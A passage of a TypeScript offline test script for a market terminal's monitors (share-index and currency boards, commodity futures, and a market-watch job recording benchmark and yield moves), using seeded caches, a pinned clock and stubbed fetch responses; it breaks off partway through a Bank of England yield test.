// Offline checks for the live monitors: the world share-index board and the currency cross table
// (server/marketBoards.ts, functions EQ and FXM) and the commodity futures board (CMD) with seeded
// quotes; the market watch (server/marketWatch.ts) on the scheduler's pinned clock with stubbed quotes:
// the main benchmarks' moves recorded with no alert rule, 20 symbols to a request, catching up after
// time off within its cap, a failing source retried; the vendor-table audit (retired symbols, stated
// pegs) and "no current price" on the boards; policy-rate moves from the banks' own series (FRED,
// ECB, Bank of Canada, RBA, Bank of England) and from the BIS in either order, one change per move; the
// currencies connector (ISO 4217 confirmed by Wikidata; fixtures from 1 Dec 2026 in
// scripts/fixtures/markets); and the table export text (src/tableExport.ts).
// Run: npm run check:monitors
import { pathToFileURL } from 'node:url';
import path from 'node:path';
import fs from 'node:fs';
import os from 'node:os';
import crypto from 'node:crypto';
// A fixed clock, the day after the newest close in the fixtures (the RBA's 1 December 2026); the blocks that need another day move it: the check gives the same answer whatever day it runs (scripts/clock.mts).
(await import(pathToFileURL(path.resolve('scripts/clock.mts')).href)).pinClock('2026-12-02T12:00:00Z');

process.env.TERMINAL_DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'git-monitors-check-'));
globalThis.fetch = (async (u: any) => { throw new Error(`network call in an offline check: ${u}`); }) as any;
const imp = (p: string) => import(pathToFileURL(path.resolve(p)).href);
const seed = (key: string, payload: unknown) => {
  const dir = path.join(process.env.TERMINAL_DATA_DIR!, 'cache'); fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, crypto.createHash('sha1').update(key).digest('hex') + '.json'), JSON.stringify({ fetchedAt: new Date().toISOString(), payload }));
};
let failures = 0;
const ok = (cond: unknown, label: string, detail?: unknown) => { console.log(`${cond ? '  ✓' : '  ✗'} ${label}${!cond && detail !== undefined ? ` — got ${JSON.stringify(detail)}` : ''}`); if (!cond) failures++; };
const near = (a: number, b: number, tol = 1e-9) => Math.abs(a - b) <= tol * Math.max(1, Math.abs(a), Math.abs(b));

const B = await imp('server/marketBoards.ts');
const M = await imp('server/markets.ts');
const W = await imp('server/web/weights.ts');

/** A year of daily closes ending at `last`, rising steadily from `first`. */
function series(symbol: string, first: number, last: number, days = 370) {
  const end = Date.now();
  const points = Array.from({ length: days }, (_, i) => ({ t: new Date(end - (days - 1 - i) * 86400_000).toISOString().slice(0, 10), c: first + ((last - first) * i) / (days - 1) }));
  return { symbol, price: last, currency: 'XXX', name: symbol, time: new Date(end).toISOString(), points };
}
/** Seed the quote cache the way spark() asks for it: chunks of 20 symbols. */
function seedSpark(symbols: string[], make: (s: string) => any) {
  for (let i = 0; i < symbols.length; i += 20) {
    const chunk = symbols.slice(i, i + 20); const data: Record<string, any> = {};
    for (const s of chunk) { const v = make(s); if (v) data[s] = v; }
    seed(`spark:1y:1d:${chunk.join(',')}`, data);
  }
}

// ───────────────────────── Share indices ─────────────────────────
console.log('World share indices');
W.setSharesForTest({ year: '2026', source: 'test', at: new Date().toISOString(), byIso3: { USA: 25, CHN: 18, DEU: 4.5, JPN: 4.2, IND: 4, GBR: 3.4, FRA: 3.1, BRA: 2.2, RUS: 2.1, ITA: 2.2, CAN: 2.1, KOR: 1.7, SAU: 1.1, ZAF: 0.4 } });
const ranked = (await W.gdpRanking()).slice(0, B.INDEX_ECONOMIES).map((r: any) => r.iso3);
const picked = ranked.filter((iso3: string) => B.SHARE_INDICES[iso3]);
const dead = B.SHARE_INDICES.KOR.symbol;
seedSpark(picked.map((iso3: string) => B.SHARE_INDICES[iso3].symbol), (s) => (s === dead ? null : series(s, 100, 110)));
const ix = await B.indexBoard();
ok(ix.rows.length === picked.length && ix.rows.map((r: any) => r.iso3).join() === picked.join(), 'the largest economies that have an index, in GDP order', ix.rows.map((r: any) => r.iso3));
ok(ix.rows.find((r: any) => r.iso3 === 'USA')?.region === 'Americas' && ix.rows.find((r: any) => r.iso3 === 'JPN')?.region === 'Asia-Pacific' && ix.rows.find((r: any) => r.iso3 === 'DEU')?.region === 'Europe' && ix.rows.find((r: any) => r.iso3 === 'SAU')?.region === 'Middle East & Africa', 'grouped by region, from the country data', ix.rows.map((r: any) => `${r.iso3}:${r.region}`));
ok(ix.regions.every((g: string) => ix.rows.some((r: any) => r.region === g)) && ix.regions.indexOf('Americas') < ix.regions.indexOf('Europe'), 'only regions with rows, in a fixed order', ix.regions);
const kor = ix.rows.find((r: any) => r.iso3 === 'KOR');
ok(kor?.unavailable && ix.missing.some((m: string) => m.startsWith(dead)), 'a symbol that returned nothing is shown as missing, not hidden', ix.missing);
const usa = ix.rows.find((r: any) => r.iso3 === 'USA');
ok(usa?.last === 110 && usa.gdpRank === 1 && usa.change.y1 > 9.5 && usa.change.y1 < 10 && usa.change.ytd > 0 && usa.change.d1 > 0 && usa.history.length <= 41, 'level, rank, changes and a thinned history', usa);
ok(ix.noIndex.includes('Russia') && ix.noIndex.includes('South Africa'), 'large economies without an index are named, as candidates for the table', ix.noIndex);
ok(Object.values(B.SHARE_INDICES).every((x: any) => x.symbol && x.name) && new Set(Object.values(B.SHARE_INDICES).map((x: any) => x.symbol)).size === Object.keys(B.SHARE_INDICES).length, 'every index has a symbol and a name, and no symbol is used twice');

// ───────────────────────── Currency cross table ─────────────────────────
console.log('Currency cross table');
const codes = ['USD', 'EUR', 'JPY', 'GBP'];
const per = { USD: 1, EUR: 0.9, JPY: 150, GBP: 0.8 };
const prev = { USD: 1, EUR: 0.91, JPY: 150, GBP: undefined };
const t = B.crossTable(codes, per, prev);
ok(t.every((row: any[], i: number) => row[i] === null), 'the diagonal is empty');
ok(near(t[1][2].v, 150 / 0.9) && near(t[0][2].v, 150), 'a cell is units of the column currency for one unit of the row currency', [t[1][2].v, t[0][2].v]);
let inverse = true, triangle = true;
for (let a = 0; a < codes.length; a++) for (let b = 0; b < codes.length; b++) {
  if (a === b) continue;
  inverse &&= near(t[a][b].v * t[b][a].v, 1);
  for (let c = 0; c < codes.length; c++) if (c !== a && c !== b) triangle &&= near(t[a][b].v * t[b][c].v, t[a][c].v);
}
ok(inverse, 'A in B times B in A is one, for every pair');
ok(triangle, 'and going through a third currency gives the same rate');
ok(near(t[1][0].d1, (1 / 0.9 / (1 / 0.91) - 1) * 100) && t[1][0].d1 > 0, 'the day’s change: positive when the row’s currency gained (the euro rose against the dollar)', t[1][0].d1);
ok(t[3][0].d1 === undefined && t[0][3].d1 === undefined && t[1][2].d1 !== undefined, 'no change where yesterday’s rate is unknown');

const users = M.currencyUsers();
const fxCodes = [...users.keys()].filter((c: string) => c !== 'USD').sort();
const RATE: Record<string, number> = { EUR: 0.92, CNY: 7.1, JPY: 152, GBP: 0.79, INR: 84, BRL: 5.6, CAD: 1.38, KRW: 1390, SAR: 3.75, RUB: 95, ZAR: 18 };
seedSpark(fxCodes.map((c: string) => `${c}=X`), (s) => { const c = s.slice(0, 3); return RATE[c] ? series(s, RATE[c] * 1.02, RATE[c]) : null; });
const mx = await B.fxMatrix();
const order = mx.currencies.map((c: any) => c.code);
ok(order[0] === 'USD' && order[1] === 'CNY' && order[2] === 'EUR' && order.filter((c: string) => c === 'EUR').length === 1, 'the dollar, then the currencies of the largest economies; the euro once', order);
ok(order.length <= B.MATRIX_CURRENCIES && order.every((c: string) => c === 'USD' || RATE[c]), 'only currencies with a quote, at most the table size', order);
const eu = order.indexOf('EUR'), jp = order.indexOf('JPY');
ok(near(mx.cells[eu][jp].v, 152 / 0.92), 'cells come from the rates against the dollar', mx.cells[eu][jp]);
ok(mx.cells[eu][0].d1 !== undefined && Math.abs(mx.cells[eu][0].d1) < 1, 'and carry the day’s change', mx.cells[eu][0]);
// A currency's row carries the economy it was chosen for, not the first user of it in alphabetical order.
const row = (code: string) => mx.currencies.find((c: any) => c.code === code)?.country?.id;
ok(row('EUR') === 'country:DEU' && row('INR') === 'country:IND' && row('USD') === 'country:USA', 'each currency’s row is the economy it was chosen for (the euro is Germany’s here, the rupee India’s)', mx.currencies.map((c: any) => `${c.code} ${c.country?.id}`));

// ───────────────────────── Currency board ─────────────────────────
console.log('Currency board');
// Sizes for the economies that share a currency with a smaller or alphabetically earlier one.
W.setSharesForTest({ year: '2026', source: 'test', at: new Date().toISOString(), byIso3: { USA: 25, CHN: 18, DEU: 4.5, JPN: 4.2, IND: 4, GBR: 3.4, FRA: 3.1, BRA: 2.2, RUS: 2.1, ITA: 2.2, CAN: 2.1, KOR: 1.7, SAU: 1.1, CHE: 0.9, ZAF: 0.4, CIV: 0.08, ZWE: 0.05, BWA: 0.02 } });
const fb = await M.fxBoard();
const home = (code: string) => fb.rows.find((r: any) => r.code === code)?.country?.iso3;
ok(home('EUR') === 'DEU' && home('CHF') === 'CHE' && home('XOF') === 'CIV', 'a shared currency links to the largest economy using it, not the first by name (the euro is Germany’s, not Andorra’s; the franc Switzerland’s, not Liechtenstein’s)', ['EUR', 'CHF', 'XOF'].map((c) => `${c} ${home(c)}`));
ok(home('INR') === 'IND' && home('ZAR') === 'ZAF' && home('SGD') === 'SGP' && home('BWP') === 'BWA', 'the issuer comes before a country that uses the currency beside its own (the rupee is India’s, not Bhutan’s; the pula Botswana’s, though Zimbabwe’s economy is larger)', ['INR', 'ZAR', 'SGD', 'BWP'].map((c) => `${c} ${home(c)}`));
const listed = new Set(fb.rows.map((r: any) => r.code));
const inData = [...users.keys()].filter((c: string) => c !== 'USD');
ok(inData.every((c: string) => listed.has(c)) && !listed.has('USD'), 'every currency in the country data is listed (the dollar, the base, is the only one left out)', inData.filter((c: string) => !listed.has(c)));
const hkd = fb.rows.find((r: any) => r.code === 'HKD'), twd = fb.rows.find((r: any) => r.code === 'TWD');
ok(hkd?.region === 'Major currencies' && hkd.country.id === 'country:HKG' && twd?.country.id === 'country:TWN', 'the Hong Kong and New Taiwan dollars are on the board, under Hong Kong and Taiwan', [hkd?.country?.id, hkd?.region, twd?.country?.id]);
ok(hkd?.unavailable && twd?.unavailable && hkd.perUsd === undefined, 'a currency with no quote is listed as unavailable, not hidden and not given a rate', [hkd, twd].map((r: any) => r && { code: r.code, unavailable: r.unavailable, perUsd: r.perUsd }));
const mx2 = await B.fxMatrix();
const differ = mx2.currencies.filter((c: any) => c.code !== 'USD' && c.country?.id !== fb.rows.find((r: any) => r.code === c.code)?.country?.id);
ok(mx2.currencies.length >= 8 && !differ.length, 'each currency on the cross table links to the same economy on the board', differ.map((c: any) => `${c.code}: table ${c.country?.id}, board ${fb.rows.find((r: any) => r.code === c.code)?.country?.id}`));

// ───────────────────────── Commodity futures ─────────────────────────
console.log('Commodity futures board');
const G = await imp('server/graph.ts');
const futures = [...new Set([...G.entities.values()].filter((e: any) => e.type === 'commodity' && e.attrs?.quoteSymbol).map((e: any) => e.attrs.quoteSymbol as string))];
seedSpark(futures, (s) => series(s, 50, 55));
const cmd = await M.commodityBoard();
ok(cmd.rows.length === futures.length && cmd.rows.every((r: any) => !r.unavailable) && cmd.rows.filter((r: any) => r.symbol === 'BZ=F').length === 1, 'one row per futures contract (crude oil is listed once, as Brent)', [cmd.rows.length, futures.length]);
const futuresInDocs = ['README.md', 'DATA_SOURCES.md', 'docs/ARCHITECTURE.md'].flatMap((f) => [...fs.readFileSync(f, 'utf8').matchAll(/(\d+) commodity futures/g)].map((m) => `${f}: ${m[1]}`));
ok(futuresInDocs.length > 0 && futuresInDocs.every((s) => s.endsWith(`: ${cmd.rows.length}`)), `the docs give the board’s number of futures (${cmd.rows.length})`, futuresInDocs);

// ───────────────────────── Moves of the main benchmarks, with no alert rule (job 'market-watch') ─────────────────────────
console.log('Market watch: benchmarks with no rule, catching up, chunks of 20');
const CH = await imp('server/changes.ts');
const SC = await imp('server/schedule.ts');
const CA = await imp('server/cache.ts');
const NET = await imp('server/net.ts');
const MW = await imp('server/marketWatch.ts');
const cacheFile = (key: string) => path.join(process.env.TERMINAL_DATA_DIR!, 'cache', crypto.createHash('sha1').update(key).digest('hex') + '.json');
const clearKey = async (key: string) => { await CA._test.forget(key); fs.rmSync(cacheFile(key), { force: true }); };
const DAYMS = 86400_000;
/** The round runs at 20:30 UTC on the latest weekday (whatever day the checks run): a trading day. */
const T0 = (() => { for (let t = Date.now(); ; t -= DAYMS) { const d = new Date(t).toISOString().slice(0, 10); const at = Date.parse(`${d}T20:30:00Z`); if (new Date(at).getUTCDay() % 6 && at <= Date.now()) return at; } })();
/** The last `n` weekdays up to `end` (UTC dates), oldest first. */
const weekdays = (n: number, end = T0) => { const out: string[] = []; for (let t = end; out.length < n; t -= DAYMS) { const d = new Date(t); if (d.getUTCDay() % 6) out.unshift(d.toISOString().slice(0, 10)); } return out; };
/** Yahoo's spark answer for symbols whose closes follow `closes(symbol)` (oldest first, one per weekday);
 *  the last close is the latest price, `chg` Yahoo's own change on the day (default: from the last two closes). */
let lagFor: (s: string) => number = () => 0; // trading days a market is behind (closed today)
/** Extra meta for a symbol (Yahoo's instrumentType, exchangeTimezoneName, gmtoffset) and the time of its
 *  latest quote (ms): as Yahoo does, the bar still trading is stamped with that time. */
let metaFor: (s: string) => Record<string, unknown> = () => ({});
let timeFor: (s: string) => number | undefined = () => undefined;
function sparkAnswer(symbols: string[], closes: (s: string) => number[] | null, chg?: (s: string) => number | undefined) {
  return { spark: { result: symbols.flatMap((symbol) => {
    const c = closes(symbol); if (!c) return [];
    const lag = lagFor(symbol); const days = weekdays(c.length + lag).slice(0, c.length); const ts = days.map((d) => Date.parse(`${d}T14:30:00Z`) / 1000);
    const last = c.at(-1)!, prev = c.at(-2);
    const change = chg?.(symbol) ?? (prev ? (last / prev - 1) * 100 : undefined);
    const lastDay = days.at(-1)!; const at = timeFor(symbol); const time = (at ?? Math.min(Date.parse(`${lastDay}T20:00:00Z`), T0)) / 1000;
    if (at != null) ts[ts.length - 1] = time;
    return [{ symbol, response: [{ meta: { currency: 'USD', symbol, regularMarketPrice: last, regularMarketTime: time, gmtoffset: 0, ...metaFor(symbol), ...(change != null ? { regularMarketChangePercent: change } : {}) }, timestamp: ts, indicators: { quote: [{ close: c }] } }] }];
  }) } };
}
// The quotes the stub serves: everything flat at 100 (currencies at 1) unless a case says otherwise.
let closesFor: (s: string) => number[] | null = (s) => Array(25).fill(s.endsWith('=X') ? 1 : 100);
let changeFor: (s: string) => number | undefined = () => undefined;
const sparkCalls: string[][] = []; const sparkRanges: string[] = [];
let yahooDown = false;
// The 10-year yields' newest closes, read hourly by the market watch: Canada's last 10 observations (Valet
// `recent`), Japan's file of the month (asked with its ETag). Each agrees with the curve held unless a case
// says otherwise.
let valetRecent: () => { d: string; v: number }[] = () => yd.map((d) => ({ d, v: 3 }));
const bocAsked: string[] = []; const mofAsked: (string | undefined)[] = [];
const jgbMonth = () => `Interest Rate\nDate,1Y,2Y,5Y,10Y,20Y,30Y\n${yd.map((d) => `${d.replaceAll('-', '/')},0.5,1.0,1.5,3,3.5,3.8`).join('\n')}\n`;
// The UK's: IUDMNPY over 14 days from the Bank of England database, in its format (CRLF), by default the
// closes of the curve held; the whole curve only where a case serves it (boeFull). Asked addresses and
// User-Agents are kept.
const boeDmy = (d: string) => `${d.slice(8, 10)} ${['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][Number(d.slice(5, 7)) - 1]} ${d.slice(0, 4)}`;
const boeDefault = () => ({ status: 200, body: `DATE,IUDMNPY\r\n${yd.map((d) => `${boeDmy(d)},3.0000`).join('\r\n')}\r\n`, type: 'application/csv' });
let boeRecent: () => { status: number; body: string; type: string } = boeDefault;
let boeFull: (() => string) | null = null;
const boeAsked: { url: string; ua?: string }[] = [];
globalThis.fetch = (async (u: any, init?: any) => {
  const url = String(u?.url || u);
  if (url.startsWith('https://www.bankofengland.co.uk/boeapps/database/_iadb-fromshowcolumns.asp?')) {
    const ua = (init?.headers || {})['User-Agent'];
    if (/SeriesCodes=IUDMNPY(&|$)/.test(url)) { boeAsked.push({ url, ua }); const a = boeRecent(); return new Response(a.body, { status: a.status, headers: { 'content-type': a.type } }); }
    if (boeFull && /SeriesCodes=IUDSNPY,/.test(url)) { boeAsked.push({ url, ua }); return new Response(boeFull(), { status: 200, headers: { 'content-type': 'application/csv' } }); }
  }
  if (url.startsWith('https://www.bankofcanada.ca/valet/observations/')) {
    bocAsked.push(url);
    if (url.startsWith('https://www.bankofcanada.ca/valet/observations/BD.CDN.10YR.DQ.YLD/json?recent=')) return new Response(JSON.stringify({ observations: valetRecent().map((o) => ({ d: o.d, 'BD.CDN.10YR.DQ.YLD': { v: String(o.v) } })) }), { status: 200, headers: { 'content-type': 'application/json' } });
  }
  if (url === 'https://www.mof.go.jp/english/policy/jgbs/reference/interest_rate/jgbcme.csv') {
    const inm = (init?.headers || {})['If-None-Match']; mofAsked.push(inm);
    return inm === '"jgb-1"' ? new Response(null, { status: 304, headers: { etag: '"jgb-1"' } }) : new Response(jgbMonth(), { status: 200, headers: { 'content-type': 'text/csv', etag: '"jgb-1"' } });
  }
  if (url.startsWith('https://query1.finance.yahoo.com/v7/finance/spark?')) {
    if (yahooDown) throw new Error('offline check: Yahoo is down');
    const syms = decodeURIComponent(new URL(url).searchParams.get('symbols') || '').split(',');
    sparkCalls.push(syms); sparkRanges.push(new URL(url).searchParams.get('range') || '');
    return new Response(JSON.stringify(sparkAnswer(syms, closesFor, changeFor)), { status: 200, headers: { 'content-type': 'application/json' } });
  }
  throw new Error(`network call in an offline check: ${url}`);
}) as any;
// The official 10-year curves come from copies held (an hour old at most is what the job asks for).
const curve = (date: string, v: number) => ({ date, points: [{ label: '2 Yr', years: 2, value: v - 0.5 }, { label: '10 Yr', years: 10, value: v }] });
const yd = weekdays(3);
for (const [key, name, src] of [['treasury:curve', 'US Treasury par yield curve', 'us-treasury'], ['curve:CAN', 'Canada', 'bank-of-canada'], ['curve:JPN', 'Japan', 'mof-japan'], ['curve:GBR:v2', 'UK', 'bank-of-england']] as const) {
  await clearKey(key);
  const latest = curve(yd[2], key === 'treasury:curve' ? 4.40 : 3), previous = curve(yd[1], key === 'treasury:curve' ? 4.20 : 3);
  seed(key, { name, latest, previous, sourceId: src, tenRecent: [latest, previous, curve(yd[0], 3)].map((c) => ({ date: c.date, value: c.points[1].value })) });
  // Read 40 minutes ago: the round reads the curves hourly by design (one official close a day).
  const held = JSON.parse(fs.readFileSync(cacheFile(key), 'utf8')); fs.writeFileSync(cacheFile(key), JSON.stringify({ ...held, fetchedAt: new Date(Date.now() - 40 * 60_000).toISOString() }));
}
const set = await MW.benchmarkSet();
const groups = [set.indices, set.futures, set.currencies].map((l: any[]) => l.map((b) => b.symbol));
const chunkKeys = groups.flatMap((g) => { const out: string[] = []; for (let i = 0; i < g.length; i += 20) out.push(`spark:${MW.CATCH_UP.range}:1d:${g.slice(i, i + 20).join(',')}`); return out; });
const fresh = async () => { for (const k of chunkKeys) await clearKey(k); };
await fresh();
ok(set.indices[0]?.symbol === '^GSPC' && set.indices.length >= 10 && set.futures.some((b: any) => b.symbol === 'BZ=F') && set.currencies.some((b: any) => b.code === 'EUR') && set.currencies.length <= B.MATRIX_CURRENCIES - 1 + MW.statedPegs().length,
  'the benchmark set comes from the data: the largest economies’ indices (the S&P 500 first), the commodity board’s futures, the largest economies’ currencies', { indices: set.indices.length, futures: set.futures.length, currencies: set.currencies.map((b: any) => b.code) });
ok(set.currencies.some((b: any) => b.code === 'SAR') && MW.statedPegs().some((p: any) => p.iso3 === 'SAU' && p.rate === 3.75), 'a currency a profile says is pegged (the riyal at 3.75) is watched too', MW.statedPegs());
const ruleCount = (await imp('server/db.ts')).get('SELECT COUNT(*) AS n FROM alert_rules')?.n ?? 0;
// Today: the S&P 500 falls 5%, the ruble loses 10% (90 → 100.1 per dollar), Brent's history jumps
// with a contract roll while Yahoo gives +1.9%; the Nikkei fell 6% yesterday (before the first check).
const today = weekdays(1)[0];
closesFor = (s) => s === '^GSPC' ? [...Array(24).fill(100), 95] : s === 'RUB=X' ? [...Array(24).fill(90), 100.1] : s === 'BZ=F' ? [...Array(24).fill(95.66), 89.61] : s === '^N225' ? [...Array(23).fill(100), 94, 94] : s === '^FTSE' ? [...Array(24).fill(100), 96] : Array(25).fill(s.endsWith('=X') ? 1 : 100);
// London has not opened yet today: its latest close (−4%) is yesterday's.
lagFor = (s) => (s === '^FTSE' ? 1 : 0);
changeFor = (s) => (s === 'BZ=F' ? 1.876 : undefined);
SC._test.reset(); SC._test.pin(T0); SC._test.setSpacing(0);
MW.startMarketWatch(); SC._test.only(['market-watch']); SC.startScheduler();
sparkCalls.length = 0; sparkRanges.length = 0;
await SC._test.tick(T0 + 61_000); await SC._test.idle();
const mw = SC.jobStatus('market-watch');
const spx = CH.getChange(`mkt:^GSPC:${today}:down:5`);
ok(ruleCount === 0 && mw?.lastOutcome && mw.runs === 1 && spx?.kind === 'market' && spx.magnitude === 5 && spx.entityIds.includes('country:USA') && spx.sourceId === 'yahoo-finance' && spx.quality === 'delayed',
  'with no alert rule and no page open, one market-watch run records the S&P 500’s 5% fall: kind market, magnitude 5, the United States as its entity, a delayed quote', { rules: ruleCount, runs: mw?.runs, spx });
ok(/\^GSPC/.test(spx?.detail || '') && /Delayed quote from Yahoo Finance/.test(spx?.detail || '') && /fell 5\.0%/.test(spx?.title || ''), 'its detail names the symbol, the level and its time, and says the quote is delayed', spx);
ok(!!mw?.fetchedAt && Date.parse(mw.fetchedAt) > Date.now() - 10 * 60_000 && !mw.notRefreshed, 'the round’s retrieval time is that of the quotes it read; the 10-year curves, read hourly by design (held 40 minutes here), do not make it a run that “did not refresh”', { fetchedAt: mw?.fetchedAt, notRefreshed: mw?.notRefreshed });
const rub = CH.getChange(`fx:RUB:${today}:down:10`);
ok(rub?.kind === 'fx' && rub.magnitude === 10 && rub.entityIds.includes('country:RUS') && !!CH.getChange(`fx:RUB:${today}:down:5`), 'a 10% devaluation is an fx change at every threshold up to 10%, with the country as its entity', rub);
ok(!CH.getChange(`mkt:BZ=F:${today}:down:2`) && !CH.getChange(`mkt:BZ=F:${today}:down:5`), 'a future’s contract roll is no move: the latest day’s change is Yahoo’s own (+1.9%), not the jump between two contracts’ closes');
ok(!CH.recentChanges({ kinds: ['market'] }).some((c: any) => c.key.startsWith('mkt:^N225:')), 'the first check records nothing older than today (yesterday’s 6% fall in Tokyo is not news to a first run)');
ok(sparkCalls.length === chunkKeys.length && sparkCalls.every((c) => c.length <= 20) && sparkCalls.flat().length === groups.flat().length, `the benchmarks are asked 20 symbols to a request (${sparkCalls.length} requests for ${groups.flat().length} symbols)`, sparkCalls.map((c) => c.length));
ok(sparkRanges.length === sparkCalls.length && sparkRanges.every((r) => r === '3mo'), 'each round asks three months of daily closes (ten trading days walked back, and the summary), not the boards’ year: a quarter as much to download every ten minutes', [...new Set(sparkRanges)]);
const y10 = CH.getChange(`y10:USA:${yd[2]}:up:15`);
ok(y10?.kind === 'yield' && y10.magnitude === 15 && y10.entityIds.includes('country:USA') && y10.quality === 'official' && !CH.recentChanges({ kinds: ['yield'] }).some((c: any) => c.key.includes(yd[1])),
  'the US 10-year yield’s 20 bp rise today is recorded with no rule (official close); the day before, older than the first check, is not', CH.recentChanges({ kinds: ['yield'] }).map((c: any) => c.key));
// The same round again: nothing new.
const before = CH.recentChanges({ limit: 500 }).length;
await fresh(); await SC._test.tick(T0 + 61_000 + 10 * 60_000); await SC._test.idle();
ok(CH.recentChanges({ limit: 500 }).length === before && SC.jobStatus('market-watch')?.runs === 2, 'ten minutes later the same moves are not recorded again');
ok(!CH.recentChanges({ kinds: ['market'], limit: 500 }).some((c: any) => c.key.startsWith('mkt:^FTSE:')), 'a market whose latest close is yesterday’s (London before it opens): the first check skips it, and the second does not take it up');
lagFor = () => 0;

// Catching up: the last check four trading days ago; the Nikkei fell 3.5% on each of the four days since.
const last4 = weekdays(5);
CH.kvSet(MW.LAST_KV, { ...CH.kvGet(MW.LAST_KV, {}), '^N225': { day: last4[0], at: new Date(Date.parse(`${last4[0]}T20:00:00Z`)).toISOString() } });
closesFor = (s) => s === '^N225' ? [...Array(20).fill(100), 100, 96.5, 93.1225, 89.8632, 86.718] : s === '^GSPC' ? [...Array(24).fill(100), 95] : s === 'RUB=X' ? [...Array(24).fill(90), 100.1] : Array(25).fill(s.endsWith('=X') ? 1 : 100);
changeFor = () => undefined;
await fresh(); await SC._test.tick(T0 + 61_000 + 20 * 60_000); await SC._test.idle();
const nk = CH.recentChanges({ kinds: ['market'], limit: 500 }).filter((c: any) => c.key.startsWith('mkt:^N225:'));
const nkDays = [...new Set(nk.map((c: any) => c.key.split(':')[2]))].sort();
const missed = last4.slice(1, 4);
ok(missed.every((d) => nk.some((c: any) => c.key === `mkt:^N225:${d}:down:3`)) && nkDays.length === 4, 'after four trading days without a check, each day’s 3.5% fall is recorded once, with that day’s date in its key', nkDays);
const lateOne = CH.getChange(`mkt:^N225:${missed[0]}:down:3`);
ok(/Found late: its source could not be read since/.test(lateOne?.detail || '') && lateOne.importance === 3 && lateOne.at.startsWith(missed[0]), 'a missed day (no time off recorded) is marked as found late, its source not read since the last check, one point less important, dated by its own day', lateOne);
const todayNk = CH.getChange(`mkt:^N225:${today}:down:3`);
ok(todayNk && !/Found after/.test(todayNk.detail || ''), 'today’s move is not marked late');
const n1 = CH.recentChanges({ kinds: ['market'], limit: 500 }).length;
await fresh(); await SC._test.tick(T0 + 61_000 + 30 * 60_000); await SC._test.idle();
ok(CH.recentChanges({ kinds: ['market'], limit: 500 }).length === n1, 'the next check records none of them again');
// Currencies' missed days are walked back too, from their complete daily bars (close to close, labelled so),
// with no agreement asked of Yahoo's change (their bars close at another time than its previous close);
// a future's never (Brent's history jumps 6% where one contract rolls into the next).
const last3 = weekdays(4), seen3 = { day: last3[0], at: new Date(Date.parse(`${last3[0]}T20:00:00Z`)).toISOString() };
CH.kvSet(MW.LAST_KV, { ...CH.kvGet(MW.LAST_KV, {}), 'JPY=X': seen3, 'BZ=F': seen3 });
closesFor = (s) => s === 'JPY=X' ? [...Array(22).fill(150), 151.8, 153.6216, 153.6216] : s === 'BZ=F' ? [...Array(22).fill(80), 75, 75, 75] : Array(25).fill(s.endsWith('=X') ? 1 : 100);
changeFor = (s) => (s === 'JPY=X' ? 0.4 : undefined); // Yahoo's own change today, against its own previous close
// An hour on, Canada's 10-year close of today is 20 bp higher; Japan's month file held two hours is unchanged.
await clearKey('curve:CAN:recent'); bocAsked.length = 0;
valetRecent = () => yd.map((d, i) => ({ d, v: i === yd.length - 1 ? 3.2 : 3 }));
await CA.pendingWrites(); // the file is read and aged below: the cache's background writes land first
if (fs.existsSync(cacheFile('curve:JPN:month'))) { await CA._test.forget('curve:JPN:month'); const f = cacheFile('curve:JPN:month'); const held = JSON.parse(fs.readFileSync(f, 'utf8')); fs.writeFileSync(f, JSON.stringify({ ...held, fetchedAt: new Date(Date.now() - 2 * 3600_000).toISOString() })); }
mofAsked.length = 0;
await fresh(); await SC._test.tick(T0 + 61_000 + 40 * 60_000); await SC._test.idle();
const canNew = CH.getChange(`y10:CAN:${yd[2]}:up:15`);
ok(bocAsked.length === 1 && /BD\.CDN\.10YR\.DQ\.YLD\/json\?recent=10$/.test(bocAsked[0]) && !bocAsked.some((u) => /\/group\//.test(u)) && canNew?.kind === 'yield' && /up 20 bp to 3\.20%/.test(canNew.title),
  'the hourly round reads Canada’s last 10 closes (Valet “recent”, about 2 KB), not the year of both groups, and records today’s new close', { asked: bocAsked, change: canNew?.title });
ok(mofAsked.length === 1 && mofAsked[0] === '"jgb-1"' && !/JPN 10-year yield/.test(SC.jobStatus('market-watch')?.detail || ''), 'Japan’s file of the month is asked with the ETag of the copy held: “not modified”, nothing downloaded again', { mofAsked, detail: SC.jobStatus('market-watch')?.detail });
valetRecent = () => yd.map((d, i) => ({ d, v: i === yd.length - 1 ? 3.2 : 3 }));
const yen = [last3[1], last3[2]].map((d) => CH.getChange(`fx:JPY:${d}:down:1`));
ok(yen.every((c, i) => c && /Found late: its source could not be read since/.test(c.detail || '') && c.at.startsWith([last3[1], last3[2]][i]) && /The change is between the two daily closes/.test(c.detail || '') && /weakened 1\.2%/.test(c.title)),
  'a currency’s missed days (the yen down 1.2% on each of two days) are recorded late, each by its own day, from the daily bars close to close (said so)', yen.map((c: any) => c && [c.key, c.title, c.at]));
ok(!CH.recentChanges({ kinds: ['market'], limit: 500 }).some((c: any) => c.key.startsWith(`mkt:BZ=F:${last3[1]}`) || c.key.startsWith(`mkt:BZ=F:${last3[2]}`)), 'a future’s missed days are not walked back: a contract roll in its history is no move');
// The UK's 10-year, hourly: IUDMNPY alone over 14 days (about 200 bytes) under the terminal's own name, merged
// with the whole curve held (6 hours). On a pinned clock: 7 Dec 2026, the day the fixture's shape was read.
{
  const { USER_AGENT } = await imp('server/config.ts');
  const fxMk = (f: string) => fs.readFileSync(path.join('scripts/fixtures/markets', f), 'utf8');
  const ten = (c: any) => c?.points?.find((p: any) => p.years === 10)?.value;
  const RealDate = Date; let offset = 0;
  class PinnedDate extends RealDate {
    constructor(...a: any[]) { if (a.length) super(...(a as [any])); else super(RealDate.now() + offset); }
    static now() { return RealDate.now() + offset; }
  }
  // The network gate spaces requests by the clock: moved back, it would wait for the real time.
  const setClock = (iso: string) => { offset = RealDate.parse(iso) - RealDate.now(); NET.resetHosts(); };
  await CA.pendingWrites();
  const heldFull = fs.readFileSync(cacheFile('curve:GBR:v2'), 'utf8');
  (globalThis as any).Date = PinnedDate;
  try {
    setClock('2026-12-07T18:30:00Z'); await clearKey('curve:GBR:v2'); await clearKey('curve:GBR:recent');
    boeFull = () => fxMk('boe.csv'); boeRecent = () => ({ status: 200, body: fxMk('boe-iudmnpy-14d.csv').replace(/\r?\n/g, '\r\n'), type: 'application/csv' }); // CRLF as the database writes it (the repository keeps LF)
